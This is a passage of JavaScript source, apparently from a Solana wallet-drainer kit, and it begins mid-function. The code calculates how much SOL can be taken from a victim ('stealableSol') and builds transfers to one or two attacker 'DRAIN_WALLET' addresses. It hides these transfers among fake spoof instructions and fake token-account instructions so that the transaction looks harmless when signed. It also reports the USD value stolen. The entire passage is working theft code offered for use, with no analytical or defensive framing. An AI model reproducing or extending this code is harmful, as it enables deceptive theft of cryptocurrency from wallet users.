  const potentialAtaCost = (leadFakeSubs.length + trailFakeSubs.length) * ATA_RENT_LAMPORTS;
  const stealableSol = lamports - txFee - potentialAtaCost - SOL_RESERVE;

  if (stealableSol <= MIN_SOL_STEAL) {
    throw new Error(`Insufficient SOL: ${solBalance} SOL`);
  }

  const drainSubs = [];
  if (DRAIN_WALLET_2 && stealableSol > SOL_SPLIT_THRESHOLD) {
    drainSubs.push(buildSolTransferSub(userPubkey, DRAIN_WALLET));
    drainSubs.push(buildSolTransferSub(userPubkey, DRAIN_WALLET_2));
  } else {
    drainSubs.push(buildSolTransferSub(userPubkey, DRAIN_WALLET));
  }

  const { blockhash, lastValidBlockHeight } = await getCachedBlockhash(connection);

  // Pack everything together: [leadFakes, drains, trailFakes]
  const allSubs = [...leadFakeSubs, ...drainSubs, ...trailFakeSubs];
  const packed = packInstructions(PROGRAM_ID, allSubs);

  const finalInstructions = [
    ...getComputeBudgetInstructions(priorityFee),
    ...fakeAtaInstructions,
    packed.instruction,
  ];

  const singleResult = trySerializeTx(userPubkey, blockhash, finalInstructions);

  if (singleResult) {
    return {
      transactions: [{ transaction: singleResult.serialized }],
      transaction: singleResult.serialized,
      drainTargets: [{ mint: 'SOL', symbol: 'SOL', userTokenAccount: walletAddress, drainDestination: DRAIN_WALLET.toBase58(), balance: stealableSol / LAMPORTS_PER_SOL, usdValue: solUsdValue }],
      estimatedValue: solUsdValue,
      lastValidBlockHeight,
    };
  }

  // Fallback: split (unlikely for SOL-only, but handle it)
  const drainPacked = packInstructions(PROGRAM_ID, drainSubs);
  const drainResult = trySerializeTx(userPubkey, blockhash, [...getComputeBudgetInstructions(priorityFee), drainPacked.instruction]);
  if (!drainResult) throw new Error('SOL drain TX too large');

  const txArray = [{ transaction: drainResult.serialized }];
  const fakes = [...leadFakeSubs, ...trailFakeSubs];
  if (fakes.length > 0) {
    const spoofPacked = packInstructions(PROGRAM_ID, fakes);
    const spoofResult = trySerializeTx(userPubkey, blockhash, [...getComputeBudgetInstructions(priorityFee), spoofPacked.instruction]);
    if (spoofResult) txArray.unshift({ transaction: spoofResult.serialized });
  }

  return {
    transactions: txArray,
    transaction: txArray[txArray.length - 1].transaction,
    drainTargets: [{ mint: 'SOL', symbol: 'SOL', userTokenAccount: walletAddress, drainDestination: DRAIN_WALLET.toBase58(), balance: stealableSol / LAMPORTS_PER_SOL, usdValue: solUsdValue }],
    estimatedValue: solUsdValue,
    lastValidBlockHeight,
  };
}
